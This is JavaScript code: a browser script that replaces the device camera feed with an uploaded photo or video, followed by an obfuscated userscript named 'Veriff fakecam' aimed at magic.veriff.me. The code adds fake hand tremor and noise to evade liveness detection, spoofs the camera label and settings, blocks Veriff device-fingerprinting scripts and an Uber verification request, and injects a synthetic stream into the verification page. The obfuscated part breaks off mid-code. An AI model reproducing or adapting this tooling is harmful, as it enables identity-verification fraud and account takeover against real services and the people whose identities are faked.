(function() {
    'use strict';
    if (window._JAPA_SISTEMA) return;
    window._JAPA_SISTEMA = true;

    // Configurações de Renderização Avançadas
    const cv = document.createElement('canvas');
    // Resolução padrão de câmera frontal de smartphone comum (Proporção 3:4 ou 9:16)
    cv.width = 720; cv.height = 1280;
    const cx = cv.getContext('2d', { alpha: false, desynchronized: true });

    const v = document.createElement('video');
    v.muted = true; v.loop = true; v.playsInline = true;
    v.setAttribute('webkit-playsinline', 'true');

    let media = null;
    let isV = false;

    // Estado expandido para simular movimentos humanos reais
    let st = {
        z: 1.1, x: 0, y: 0, t: 0,
        live: true,
        pulseSpeed: 0.02,
        aiEnhance: true,
        noiseIntensity: 0.02, // Adiciona leve ruído analógico de câmera escura
        invert: false // Nova propriedade para controle da inversão
    };

    function injetarPainel() {
        if (document.getElementById('stealth-floating-btn')) return;

        // Botão Flutuante Principal
        const floatBtn = document.createElement('div');
        floatBtn.id = 'stealth-floating-btn';
        floatBtn.innerText = 'JAPA';
        floatBtn.style = "position:fixed!important;top:20px!important;right:20px!important;z-index:2147483647;background:#00E5FF;color:#000;padding:12px 16px;border-radius:24px;font-family:sans-serif;font-size:11px;font-weight:bold;box-shadow:0 4px 12px rgba(0,229,255,0.4);cursor:move;user-select:none;touch-action:none;will-change:transform;";

        // Painel de Controle
        const ui = document.createElement('div');
        ui.id = 'stealth-ui';
        ui.style = "position:fixed!important;top:75px!important;right:20px!important;width:140px!important;z-index:2147483647;background:rgba(15,15,15,0.96);padding:10px;border-radius:16px;border:1px solid #00E5FF;font-family:sans-serif;box-shadow:0 8px 32px rgba(0,0,0,0.5);display:none;user-select:none;touch-action:none;box-sizing:border-box;cursor:move;will-change:transform;";

        ui.innerHTML = `
            <div style="display:flex;flex-direction:column;gap:10px;align-items:center;width:100%;pointer-events:auto;">
                <label style="display:flex;width:100%;height:32px;background:#00E5FF;color:#000;border-radius:6px;font-size:9px;font-weight:bold;cursor:pointer;align-items:center;justify-content:center;text-align:center;box-sizing:border-box;">
                    INJECT MEDIA
                    <input type="file" id="f" accept="image/*,video/*" style="display:none;">
                </label>

                <div class="grid-control">
                    <div></div>
                    <button class="bt dir" onclick="window._v('up')">▲</button>
                    <div></div>
                    <button class="bt dir" onclick="window._v('left')">◀️</button>
                    <button id="lv" onclick="window._v('live')" style="background:#0c5;color:#fff;border:none;border-radius:6px;font-weight:bold;font-size:9px;cursor:pointer;">LIVE</button>
                    <button class="bt dir" onclick="window._v('right')">▶️</button>
                    <div></div>
                    <button class="bt dir" onclick="window._v('down')">▼</button>
                    <div></div>
                </div>

                <button id="ai-btn" onclick="window._v('ai')" style="width:100%;height:28px;background:#00E5FF;color:#000;border:none;border-radius:6px;font-weight:bold;font-size:9px;cursor:pointer;box-shadow:0 0 10px #00E5FF;">NATURAL</button>

                <!-- NOVO BOTÃO INVERTER -->
                <button id="invert-btn" onclick="window._v('invert')" style="width:100%;height:28px;background:#111;color:#00E5FF;border:1px solid #00E5FF;border-radius:6px;font-weight:bold;font-size:9px;cursor:pointer;">INVERTER</button>

                <div style="display:flex;width:100%;gap:6px;">
                    <div class="sub-block"><span class="label-tag">ZOOM</span><div style="display:flex;gap:2px;width:100%;"><button class="bt micro" onclick="window._v('z+')">+</button><button class="bt micro" onclick="window._v('z-')">-</button></div></div>
                    <div class="sub-block"><span class="label-tag">TREMOR</span><div style="display:flex;gap:2px;width:100%;"><button class="bt micro" onclick="window._v('p+')">+</button><button class="bt micro" onclick="window._v('p-')">-</button></div></div>
                </div>
            </div>
            <style>
                .grid-control { display: grid; grid-template-columns: repeat(3, 1fr); gap: 4px; width: 100%; height: 90px; }
                .bt { background:#222!important; color:#00E5FF!important; border:1px solid #333!important; font-weight:bold!important; border-radius:6px!important; font-size:11px; cursor:pointer; }
                .bt:active { background:#00E5FF!important; color:#000!important; }
                .sub-block { display:flex; flex-direction:column; align-items:center; gap:2px; width:50%; background:#1a1a1a; padding:4px; border-radius:6px; }
                .label-tag { color:#666; font-size:7px; font-weight:bold; }
                .bt.micro { height:20px; width:100%; }
            </style>
        `;

        document.body.appendChild(floatBtn);
        document.body.appendChild(ui);

        let cancelBtnClick = false;
        floatBtn.addEventListener('click', () => { if (!cancelBtnClick) ui.style.display = ui.style.display === 'none' ? 'block' : 'none'; });

        document.getElementById('f').onchange = (e) => {
            const file = e.target.files[0];
            if(!file) return;
            const url = URL.createObjectURL(file);
            if (file.type.startsWith('video/')) {
                isV = true; v.src = url;
                v.play().catch(() => {
                    const t = () => { v.play(); document.removeEventListener('touchstart', t); };
                    document.addEventListener('touchstart', t);
                });
                media = v;
            } else {
                isV = false; const i = new Image();
                i.onload = () => { media = i; };
                i.src = url;
            }
        };

        const setupDraggable = (element, isButton) => {
            let active = false, currentX, currentY, initialX, initialY;
            const dragStart = (e) => {
                if (isButton && e.target !== element) return;
                if (!isButton && ['BUTTON', 'INPUT', 'LABEL'].includes(e.target.tagName)) return;
                let event = e.type === "touchstart" ? e.touches[0] : e;
                initialX = event.clientX - element.offsetLeft; initialY = event.clientY - element.offsetTop;
                active = true; if (isButton) cancelBtnClick = false;
            };
            const dragMove = (e) => {
                if (!active) return; e.preventDefault(); if (isButton) cancelBtnClick = true;
                let event = e.type === "touchmove" ? e.touches[0] : e;
                currentX = event.clientX - initialX; currentY = event.clientY - initialY;
                element.style.left = currentX + "px"; element.style.top = currentY + "px"; element.style.right = "auto";
            };
            const dragEnd = () => { if (active) { active = false; if (isButton) setTimeout(() => cancelBtnClick = false, 40); } };
            element.addEventListener('mousedown', dragStart); document.addEventListener('mousemove', dragMove, { passive: false }); document.addEventListener('mouseup', dragEnd);
            element.addEventListener('touchstart', dragStart, { passive: false }); document.addEventListener('touchmove', dragMove, { passive: false }); document.addEventListener('touchend', dragEnd);
        };
        setupDraggable(floatBtn, true); setupDraggable(ui, false);
    }

    window._v = (cmd) => {
        if(cmd === 'z+') st.z += 0.05; if(cmd === 'z-') st.z -= 0.05;
        if(cmd === 'up') st.y -= 15; if(cmd === 'down') st.y += 15;
        if(cmd === 'left') st.x += 15; if(cmd === 'right') st.x -= 15;
        if(cmd === 'p+') st.pulseSpeed = Math.min(st.pulseSpeed + 0.005, 0.1);
        if(cmd === 'p-') st.pulseSpeed = Math.max(st.pulseSpeed - 0.005, 0.0);
        if(cmd === 'live') { st.live = !st.live; document.getElementById('lv').style.background = st.live ? "#0c5" : "#d22"; }
        if(cmd === 'ai') {
            st.aiEnhance = !st.aiEnhance;
            const btn = document.getElementById('ai-btn');
            btn.style.background = st.aiEnhance ? "#00E5FF" : "#111";
            btn.style.color = st.aiEnhance ? "#000" : "#00E5FF";
        }
        // Comando para inverter a foto
        if(cmd === 'invert') {
            st.invert = !st.invert;
            const btn = document.getElementById('invert-btn');
            btn.style.background = st.invert ? "#00E5FF" : "#111";
            btn.style.color = st.invert ? "#000" : "#00E5FF";
            btn.style.border = st.invert ? "1px solid #00E5FF" : "1px solid #00E5FF";
        }
    };

    function loop() {
        cx.fillStyle = "#0c0a0f";
        cx.fillRect(0, 0, cv.width, cv.height);

        if (media) {
            if (st.live) st.t += st.pulseSpeed;

            const mw = isV ? v.videoWidth : media.width;
            const mh = isV ? v.videoHeight : media.height;

            if(mw > 0) {
                let s = Math.max(cv.width / mw, cv.height / mh) * st.z;

                // Simulação Matemática de tremor de mão humana (Ruído Perlin simplificado)
                let humanTremorX = st.live ? (Math.sin(st.t * 1.7) * 2.5) + (Math.cos(st.t * 3.1) * 1.2) : 0;
                let humanTremorY = st.live ? (Math.cos(st.t * 1.2) * 3.0) + (Math.sin(st.t * 2.5) * 1.5) : 0;

                cx.save();
                // Espelhar horizontalmente para parecer câmera frontal padrão (somente se invert estiver ativo)
                if (st.invert) {
                    cx.translate(cv.width, 0); cx.scale(-1, 1);
                }

                if (st.aiEnhance) {
                    // Ajuste de nitidez, contraste leve e granulação digital nativa de câmeras mobile
                    cx.filter = "contrast(1.08) saturate(1.04) brightness(1.01)";
                } else {
                    cx.filter = "none";
                }

                cx.drawImage(media, (cv.width - mw*s)/2 + st.x + humanTremorX, (cv.height - mh*s)/2 + st.y + humanTremorY, mw*s, mh*s);
                cx.restore();

                // Injeta um ruído imperceptível de ISO (evita que algoritmos detectem uma imagem estática perfeita)
                if (st.live && st.aiEnhance) {
                    cx.fillStyle = `rgba(255,255,255,${Math.random() * 0.015})`;
                    cx.fillRect(0, 0, cv.width, cv.height);
                }
            }
        }
        requestAnimationFrame(loop);
    }

    // Interceptador e Emulador de Hardware de Câmera Nativa
    const hook = () => {
        if (!navigator.mediaDevices || navigator.mediaDevices._h) return;
        navigator.mediaDevices._h = true;

        const gUM = navigator.mediaDevices.getUserMedia.bind(navigator.mediaDevices);

        navigator.mediaDevices.getUserMedia = async (c) => {
            if (c && c.video) {
                injetarPainel();
                loop();

                const stream = cv.captureStream(30);
                const track = stream.getVideoTracks()[0];

                // Força o navegador a pensar que as configurações vêm de um hardware físico real
                const originalGetSettings = track.getSettings.bind(track);
                track.getSettings = () => {
                    return Object.assign({}, originalGetSettings(), {
                        width: cv.width,
                        height: cv.height,
                        frameRate: 30,
                        facingMode: "user" // Define estritamente como câmera frontal
                    });
                };

                // Mock do rótulo da câmera
                Object.defineProperty(track, 'label', { get: () => "Camera Frontal Nativa" });

                return stream;
            }
            return gUM(c);
        };
    };

    hook();
    setInterval(hook, 1000);
})();



// ==UserScript==
// @name         Veriff fakecam
// @namespace    https://viayoo.com/
// @version      1.0
// @description  try to take over the world!
// @author       You
// @run-at       document-end
// @match        https://magic.veriff.me/*
// @grant        none
// ==/UserScript==

function a0a(){const b9=['su1h','ywrKrxzLBNrmAxn0zw5LCG','vxnVigrLigv2ywWGyMXVCxvLywrVlG','ChGSia','C2vSzwn0','rxHJBhvPCIbnW61KAwe','BM9Uzq','B2jZzxj2zq','CMvTB3zL','nZiWEdeYodaGkeHekq','C2LU','zg9JDw1LBNrfBgvTzw50','CgXHEq','Aw5WDxq','B25JAgfUz2u','mtjWEa','ywrKvhjHy2S','BwLU','CMvWBgfJzq','CxvLCNLtzwXLy3rVCG','y3jLyxrLrwXLBwvUDa','CZv3Dtq4zG','sw1Hz2vTifnLBgvJAw9UywrH','mJbWEa','DhjHBNnMB3jT','mZi1nZi2ogLfs0PYEG','C3r5Bgu','Dg9mB3DLCKnHC2u','ntLKD1bqA1K','sunfienHBMrPzgf0ztO','y2fUzgLKyxrL','twvUC2fNzw0GCMvJzwjPzge6ia','CMfUz2u','z2v0sw1Hz2veyxrH','y2XHC3nmAxn0','ChGP','Bg9N','zgL2','vxnVigrLiez1BMn0Aw9UigjSB3f1zwfKBY4','re9nq29UDgvUDeXVywrLza','Aw1Hz2u','D2HPDgu','ChjVDg90ExbL','zML4zwq','mtbWEa','DgfNtMfTzq','yxr0CMLIDxrLCW','nJK3mJm2mg9lELPZDq','mtq0mhGYntyWicHrDwfKieHekq','mZiXntzAweTKtMi','nxb4','mtbnrMPxq3q','Ahr0Chm6lY9TywDPyY52zxjPzMyUBwuVyxbPl3yYl2v2zw50CW','zM9YrwfJAa','y29UDgvUDerVy3vTzw50','y3jLyxrLt2jQzwn0vvjm','sw1Hz2vTihnLBgvJAw9UywrHoG','u2nYAxb0igjSB3f1zwfKBZOG','CMDIysGWlcaWlcaWlcaWlJCP','qMXVyIbKzxrLy3rHzg86ia','Bwf4','y29UDgfPBNm','uMvZB2X1W6FdO28','zM9UDfDLAwDODa','C3rHCNrZv2L0Aa','zMLSBfjLy3q','Dgv4DefSAwDU','qNLWyxnZigfWBgLJywrV','q2fUywWGzguGzgfKB3mGywjLCNrVlG','nJu0otmZuuz1DvHp','sw50zw5ZAwrHzguGzg8GuNxdRwrV','yMLUza','Ahr0Chm6lY9TywDPyY52zxjPzMyUBwuVyxbPl3yYl3zLCMLMAwnHDgLVBNmVkG','BwfYz2LUvg9W','zMXLEa','yM9YzgvYqM90Dg9T','C3rLCa','z2v0q29UDgv4Da','qMXVCxvLAw8GzguGCMvXDwLZACoNW6nVigzLDgnOoIa','B3b0Aw9U','CMvHzhLtDgf0zq','zMLSzxm','C29Tzq','yJfJn3bZANKGyNq1CxD0zIbPmwnMow0WAq','y3jVC3nVCMLNAw4','yxr0CMLIDxrLtMfTzq','u0nssvbu','z2v0vhjHy2TZ','C3jJt2jQzwn0','B3bHy2L0Eq','y2vUDgvY','mJqWEdmYmcaOuvzhqsK','qhbHDg9ICMfIBW','DhjHy2S','nZi0nJu1n0nJEvjlvW','AgvPz2H0','zM9UDfnPEMu','yxbWBhK','zgLZCgXHEq','zxzHBa','C2nYAxb0','yJfJn3bZANKGyNq1CxD0zIbZzwi5DZDJ','DMLKzw8VkG','Bw92zvrV','y29UDhjVBhm','y2XPy2S','mteYnxGYndm2icHPugHVBMuGwc9yuY8XmsbqCM8P','zMXVB3i','DMfSDwu','BgLUzvrV','DgfYz2v0','yMvNAw5qyxrO','yNv0Dg9U','y2fWDhvYzvn0CMvHBq','u2vSzwnPB25HCIbgB3rV','C3r1BJPZDhvUlMWUz29Vz2XLlMnVBtOXotmWmG','zgf0yq','ntqWEdCYmcaOugfKCSoJBYK','CMvTB3zLqxr0CMLIDxrL','BgvMDa','odq0mtm0mKHSzgnqCa','ANvZDgLMEunVBNrLBNq','C2v0tg9JywXezxnJCMLWDgLVBG','mtaWjq','mZiWEdq4mcaOsfzhqsK','Bxv0zwq','zhjHD0LTywDL','lNz2AMjNzheGDMLKzw8JBwfPBI12AwrLBW','DMLKzw8','zMLSzq','C3rYB2TL','D2LKDgG','yxbWzw5Kq2HPBgq','tw92zxiGrxnXDwvYzgeVrgLYzwL0yq','neDrsxDzsq','zMv0y2G','CxvLCNLtzwXLy3rVCKfSBa','z2v0u2vUzgvYCW','C3jJ','mtaW','Aw5UzxjuzxH0','mZyWEdy0mcaOBKHekq','CMfUzg9T','BwfYz2LUqM90Dg9T','ndGL','mxb4ihnVBgLKihjNyMeOmJu1lcaYntuSidi1nsWGmc4Zkq','D2fYBG','y3jLyxrLrgf0yunOyw5UzwW','zMfRzvDLyMnHBq','B3bLBG','qMXVyIbZDwjZDgL0DCoTzg8GCg9YoIa','q2fUywWGzguGzgfKB3mGywjLCNrVihbHCMeGDhldOwzLz28GzMfSC28U','BwfW','B25TzxnZywDL','yMXVyJO','ksb0CMfUC2XHDguO','B25VCgvU','rNvUy3rPB24','zMLSBfn0EwXL','AwzYyw1L','y29SB3i','mtzWEa','C3bSAxq','y2fUDMfZ','C3bHy2uTyMv0D2vLBG','Cg9ZAxrPB24','yM9KEq','Dg9W','lNz2AMjNzheGAw1N','C2v0qxr0CMLIDxrL','BgfIzwW','mta4mhGXotiWicHgDwXSieHekq','yMfJA2DYB3vUza','zgvMAw5LuhjVCgvYDhK','nJmYmtK1v09rDhzN','Bg9HzgLUzW','CMDIysGYntuSmJu1ldi1nsW','Aw1Hz2uVkG','ywrKzwroB2rLCW','C2nHBguO','yMP1y2jVCq','DhLWzq','vxnVigrLigrVy3vTzw50lNDYAxrLigjSB3f1zwfKBY4','yMXVy2S'];a0a=function(){return b9;};return a0a();}function a0b(a,b){const c=a0a();return a0b=function(d,e){d=d-0xa8;let f=c[d];if(a0b['TmWThp']===undefined){var g=function(l){const m='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';let n='',o='';for(let p=0x0,q,r,s=0x0;r=l['charAt'](s++);~r&&(q=p%0x4?q*0x40+r:r,p++%0x4)?n+=String['fromCharCode'](0xff&q>>(-0x2*p&0x6)):0x0){r=m['indexOf'](r);}for(let t=0x0,u=n['length'];t<u;t++){o+='%'+('00'+n['charCodeAt'](t)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(o);};a0b['ggcfcA']=g,a=arguments,a0b['TmWThp']=!![];}const h=c[0x0],i=d+h,j=a[i];return!j?(f=a0b['ggcfcA'](f),a[i]=f):f=j,f;},a0b(a,b);}(function(a,b){const ap=a0b,c=a();while(!![]){try{const d=parseInt(ap(0xc7))/0x1*(-parseInt(ap(0xdc))/0x2)+parseInt(ap(0xf0))/0x3+-parseInt(ap(0x131))/0x4*(parseInt(ap(0x159))/0x5)+parseInt(ap(0xc4))/0x6+parseInt(ap(0x123))/0x7+-parseInt(ap(0xda))/0x8+parseInt(ap(0x109))/0x9*(parseInt(ap(0xde))/0xa);if(d===b)break;else c['push'](c['shift']());}catch(e){c['push'](c['shift']());}}}(a0a,0xc9952),((()=>{const aq=a0b;let j=[{'old':aq(0x110),'new':aq(0xfe)},{'old':aq(0xc0),'new':aq(0x15f)}];function k(a2){const ar=aq;0x1===a2['nodeType']&&j[ar(0xe0)](({old:a3,new:a4})=>{const as=ar;a3[as(0x14d)]('\x20')[as(0xfd)](a5=>a2['classList'][as(0xe8)](a5))&&(a2[as(0xcd)][as(0xb3)](...a3[as(0x14d)]('\x20')),a2[as(0xcd)]['add'](...a4[as(0x14d)]('\x20')));});}j[aq(0xe0)](({old:a2})=>{const at=aq;document[at(0x133)]('.'+a2['replace'](/\s/g,'.'))[at(0xe0)](a3=>k(a3));});let q=new MutationObserver(a2=>{const au=aq;a2[au(0xe0)](a3=>{const av=au;a3['addedNodes'][av(0xe0)](a4=>{k(a4),a4['querySelectorAll']&&j['forEach'](({old:a5})=>{const aw=a0b;a4[aw(0x133)]('.'+a5[aw(0xbd)](/\s/g,'.'))[aw(0xe0)](a6=>k(a6));});});});}),z=(q[aq(0xb2)](document['body'],{'childList':!0x0,'subtree':!0x0}),setInterval(function(){const ax=aq;document[ax(0x133)](ax(0x14a))[ax(0xe0)](a2=>{const ay=ax;try{var a3=a2[ay(0xe1)]||a2['contentWindow']['document'];q[ay(0xb2)](a3[ay(0x151)],{'childList':!0x0,'subtree':!0x0});}catch(a4){}});},0x7d0),[aq(0xf3),'https://static.veriff.com/r/end-user-web/4.151.0/static/scripts/device-id.js','https://bonjour.uber.com/api/getLastVerificationFeatures?localeCode=pt-BR',aq(0xdf),'https://magic.veriff.me/api/v2/sessions']);function A(){const az=aq;let a2=document[az(0xbf)][az(0xf2)](document),a3=(document[az(0xbf)]=function(a7){const aA=az;let a8=a2(a7);return aA(0x10f)===a7[aA(0xc6)]()&&Object[aA(0x158)](a8,aA(0x135),{'set'(a9){const aB=aA;z[aB(0xfd)](aa=>a9[aB(0xeb)](aa[aB(0xbd)]('*','')))||a8[aB(0x154)](aB(0x135),a9);}}),a8;},Element[az(0xd5)][az(0x154)]),a4=(Element[az(0xd5)]['setAttribute']=function(a7,a8){const aC=az;'src'===a7&&z['some'](a9=>a8[aC(0xeb)](a9[aC(0xbd)]('*','')))||a3[aC(0x10c)](this,arguments);},Node['prototype'][az(0x12f)]);Node[az(0xd5)][az(0x12f)]=function(a7){const aD=az;if(aD(0x101)!==a7['tagName']||!z['some'](a8=>a7['src'][aD(0xeb)](a8['replace']('*',''))))return a4[aD(0x10c)](this,arguments);},window[az(0x10e)]=function(){const aE=az;return console['warn'](aE(0xad)),null;},window[az(0x148)]=function(){const aF=az;return console[aF(0x13d)](aF(0xd1)),function(){};},document['write']=function(){const aG=az;console[aG(0x13d)](aG(0xa9));},new MutationObserver(a7=>{const aH=az;a7[aH(0xe0)](a8=>{const aI=aH;a8[aI(0x15d)][aI(0xe0)](a9=>{const aJ=aI;'SCRIPT'===a9[aJ(0xd8)]&&z[aJ(0xfd)](aa=>a9['src'][aJ(0xeb)](aa[aJ(0xbd)]('*','')))&&(a9[aJ(0xb3)](),console[aJ(0x13d)](aJ(0xe4),a9['src']));});});})[az(0xb2)](document[az(0xb6)],{'childList':!0x0,'subtree':!0x0});let a5=window[az(0x132)],a6=(window[az(0x132)]=function(...a7){const aK=az;return z[aK(0xfd)](a8=>a7[0x0]['startsWith'](a8['replace']('*','')))?(console[aK(0x13d)](aK(0xf9),a7[0x0]),new Promise(()=>{})):a5(...a7);},XMLHttpRequest[az(0xd5)]['open']);XMLHttpRequest['prototype'][az(0x140)]=function(a7,a8,...a9){const aL=az;if(!z['some'](aa=>a8[aL(0xeb)](aa[aL(0xbd)]('*',''))))return a6[aL(0x10c)](this,[a7,a8,...a9]);console[aL(0x13d)]('Bloqueio\x20de\x20requisição\x20XHR:\x20',a8);};}aq(0x15a)===document[aq(0xfb)]?window[aq(0xac)](aq(0xd2),A):A(),A();var B,D,F=document[aq(0xbf)]('div');F[aq(0xc5)][aq(0x150)]=aq(0xd6),F[aq(0xc5)][aq(0x152)]=aq(0xc2),F[aq(0xc5)][aq(0x122)]=aq(0xc2),F[aq(0xc5)][aq(0x12e)]='250px',F[aq(0xc5)]['padding']='10px',F[aq(0xc5)][aq(0x157)]=aq(0xe5),F['style']['borderRadius']=aq(0xd7),F[aq(0xc5)][aq(0x14b)]=aq(0xd4),F[aq(0xc5)]['zIndex']=0x3e8,document[aq(0x151)]['appendChild'](F),(B=document['createElement']('div'))[aq(0xc5)][aq(0xed)]=aq(0x105),B[aq(0xc5)][aq(0x10b)]=aq(0x14c),B[aq(0xc5)][aq(0xea)]='bold',B[aq(0xc5)][aq(0x13a)]=aq(0xd7),B['style']['padding']=aq(0xdd),B[aq(0xc5)][aq(0xf6)]=aq(0x13c),(K=document['createElement'](aq(0xd0)))[aq(0x137)]='Pato\x20Das\x20Contas',(D=document[aq(0xbf)](aq(0xd0)))[aq(0x137)]=aq(0x107),D['style'][aq(0x10b)]=aq(0xba),D[aq(0xc5)][aq(0x104)]='0.7',B['appendChild'](K),B[aq(0x12f)](D),F['appendChild'](B);let G=document[aq(0xbf)](aq(0x11b)),H=(G['innerText']=aq(0x11d),G[aq(0xc5)][aq(0x12e)]=aq(0x126),F[aq(0x12f)](G),document[aq(0xbf)]('button')),I=(H['innerText']='Selecionar\x20Vídeo',H['style']['width']=aq(0x126),H[aq(0xc5)][aq(0xf4)]='5px',F[aq(0x12f)](H),document[aq(0xbf)](aq(0x11b))),J=(I[aq(0x137)]=aq(0xb0),I[aq(0xc5)][aq(0x12e)]=aq(0x126),I[aq(0xc5)][aq(0xf4)]=aq(0xdd),I[aq(0xc5)][aq(0x10d)]=aq(0xb1),F[aq(0x12f)](I),(K=document[aq(0xbf)](aq(0x155)))[aq(0x137)]=aq(0xe9),K[aq(0xc5)]['display']=aq(0xaa),K['style']['marginTop']=aq(0xd7),F[aq(0x12f)](K),document['createElement'](aq(0xaf)));J[aq(0xc5)][aq(0x12e)]='100%',J[aq(0xc5)][aq(0xf4)]=aq(0xdd),F[aq(0x12f)](J),[{'width':0xf0,'height':0x140,'label':aq(0x106)},{'width':0x140,'height':0x1e0,'label':aq(0x127)},{'width':0x168,'height':0x280,'label':aq(0x138)},{'width':0x1e0,'height':0x320,'label':'480x800\x20(WVGA)'},{'width':0x21c,'height':0x2d0,'label':aq(0x120)},{'width':0x2d0,'height':0x500,'label':aq(0xb4)},{'width':0x438,'height':0x780,'label':aq(0x156)},{'width':0x5a0,'height':0xa00,'label':aq(0xdb)},{'width':0x2ee,'height':0x536,'label':'750x1334\x20(iPhone\x206/7/8)'},{'width':0x33c,'height':0x700,'label':'828x1792\x20(iPhone\x20XR/11)'},{'width':0x465,'height':0x984,'label':aq(0x115)},{'width':0x4da,'height':0xa80,'label':'1242x2688\x20(iPhone\x20XS\x20Max/11\x20Pro\x20Max)'}][aq(0xe0)](a2=>{const aM=aq;var a3=document['createElement'](aM(0xfa));a3[aM(0x117)]=a2[aM(0x12e)]+'x'+a2[aM(0x10a)],a3[aM(0x137)]=a2['label'],0x21c===a2[aM(0x12e)]&&0x2d0===a2[aM(0x10a)]&&(a3['selected']=!0x0),J['appendChild'](a3);}),(D=document[aq(0xbf)](aq(0x155)))['innerText']='Zoom',D[aq(0xc5)][aq(0x10d)]=aq(0xaa),D['style'][aq(0xf4)]=aq(0xd7),F[aq(0x12f)](D),(B=document[aq(0xbf)](aq(0xb8)))[aq(0xa8)]=aq(0xcb),B['min']='1',B[aq(0xe7)]='3',B[aq(0xf7)]='0.1',B[aq(0x117)]='1',B[aq(0xc5)]['width']='100%',F[aq(0x12f)](B),(K=document[aq(0xbf)](aq(0x155)))[aq(0x137)]=aq(0x130),K[aq(0xc5)]['display']=aq(0xaa),K[aq(0xc5)][aq(0xf4)]=aq(0xd7),F[aq(0x12f)](K),(D=document[aq(0xbf)](aq(0xb8)))[aq(0xa8)]=aq(0xcb),D[aq(0xbc)]='-200',D['max']='200',D[aq(0xf7)]='1',D[aq(0x117)]='0',D[aq(0xc5)]['width']=aq(0x126),F[aq(0x12f)](D),((K=document[aq(0xbf)](aq(0xd0)))[aq(0xc5)]['display']=aq(0xf5),K['style'][aq(0x124)]=aq(0x14f),K['style'][aq(0xf4)]=aq(0xd7),F['appendChild'](K));var K,L=document['createElement'](aq(0x11b)),N=(L['innerText']='▲',L['style'][aq(0x12e)]=aq(0x13b),K[aq(0x12f)](L),document[aq(0xbf)](aq(0x11b)));N[aq(0x137)]='▼',N[aq(0xc5)][aq(0x12e)]=aq(0x13b),K['appendChild'](N),(K=document[aq(0xbf)](aq(0x155)))[aq(0x137)]=aq(0xf1),K[aq(0xc5)][aq(0x10d)]=aq(0xaa),K[aq(0xc5)][aq(0xf4)]='10px',F['appendChild'](K),(K=document['createElement'](aq(0xb8)))[aq(0xa8)]='range',K['min']='0',K[aq(0xe7)]=aq(0x136),K['step']='1',K[aq(0x117)]='20',K[aq(0xc5)]['width']=aq(0x126),F[aq(0x12f)](K);let O=null,P=null,Q=null,R=0x1,U=0x0,V=0x0,W={'width':0x21c,'height':0x2d0},X=0x14;function Y(){const aN=aq;var a2=document[aN(0xbe)](aN(0x12a))||document[aN(0xbe)](aN(0x153));a2&&(a2[aN(0xc5)][aN(0xc3)]=aN(0x15e)+R+aN(0x146)+U+aN(0xae)+V+aN(0xce));}function Z(a2){return new Promise(a3=>{const aO=a0b;var a4=document['createElement'](aO(0xb8));a4[aO(0xa8)]=aO(0x12c),a4['accept']=aO(0xd3)===a2?aO(0x15c):aO(0x111),a4[aO(0xb9)]=function(a5){const aP=aO;a5=a5[aP(0x119)][aP(0xfc)][0x0],a5&&a3(URL[aP(0xe2)](a5));},a4[aO(0x114)]();});}async function a0(){const aQ=aq;let a2=document[aQ(0xbe)](aQ(0x12a));if(a2&&P){var a3=document['createElement'](aQ(0x14e));let a6=a3[aQ(0xf8)]('2d'),a7=W[aQ(0x12e)],a8=W['height'];a3[aQ(0x12e)]=a7,a3[aQ(0x10a)]=a8;var a4=P[aQ(0x12e)]/P[aQ(0x10a)],a5=a7/a8;let a9,aa,ab,ac,ad=(ac=a5<a4?(aa=a8,a9=aa*a4,ab=(a7-a9)/0x2,0x0):(a9=a7,aa=a9/a4,ab=0x0,(a8-aa)/0x2),0x0),ae=0x0,af=0x0;!function ai(){const aR=aQ;a6['clearRect'](0x0,0x0,a7,a8),ad+=Math[aR(0x139)]()-0.5,ae+=Math[aR(0x139)]()-0.5;var aj,ak,al=0x2*Math[aR(0xb5)](0.1*af),al=(a6[aR(0x129)](P,ab+ad+al,ac+ae,a9,aa),a6[aR(0xcc)](0x0,0x0,a7,a8)),am=al[aR(0x11f)];for(let ao=0x0;ao<am['length'];ao+=0x4){var an=(Math[aR(0x139)]()-0.5)*X;am[ao]+=an,am[ao+0x1]+=an,am[ao+0x2]+=an,am[ao+0x2]+=0xa,Math[aR(0x139)]()<0.02&&(am[ao]+=0x1e,am[ao+0x1]-=0x1e,am[ao+0x2]+=0x1e);}Math[aR(0x139)]()<0.05&&(ak=Math[aR(0x116)](Math[aR(0x139)]()*a8),aj=Math[aR(0x116)](0xa*Math['random']())+0x2,a6[aR(0x149)]=aR(0x15b)+0.2*Math[aR(0x139)]()+')',a6[aR(0xec)](0x0,ak,a7,aj)),Math[aR(0x139)]()<0.02&&(ak=Math[aR(0x116)](Math[aR(0x139)]()*a8),a6['strokeStyle']=aR(0x15b)+0.3*Math[aR(0x139)]()+')',a6['lineWidth']=0x2,a6[aR(0x11a)](),a6[aR(0x112)](0x0,ak),a6[aR(0x118)](a7,ak),a6[aR(0x12d)]()),a6['putImageData'](al,0x0,0x0),af++,requestAnimationFrame(ai);}();let ag=a3[aQ(0x11c)](0x3c),ah=new RTCPeerConnection();ag['getTracks']()['forEach'](aj=>ah[aQ(0xbb)](aj,ag)),(a5=ah['createDataChannel'](aQ(0x13f)),a4=(a5[aQ(0x147)]=()=>console[aQ(0xcf)](aQ(0x142)),a5[aQ(0x144)]=aj=>console[aQ(0xcf)](aQ(0xca),aj['data']),ah['onicecandidate']=aj=>{const aS=aQ;aj['candidate']&&console['log'](aS(0xc8),aj[aS(0xc9)]);},await ah['createOffer']())),(await ah[aQ(0x125)](a4),console[aQ(0xcf)](aQ(0xee)),setTimeout(()=>{const aT=aQ;var aj=new MediaStream(ah[aT(0x134)]()[aT(0x143)](ak=>ak[aT(0x108)]));a2[aT(0x103)]=aj,a2[aT(0xb7)]();},0x7d0));}}function a1(){const aX=aq;new MutationObserver(a2=>{const aU=a0b;a2[aU(0xe0)](a3=>{const aV=aU;a3[aV(0x15d)][aV(0xe0)](a4=>{const 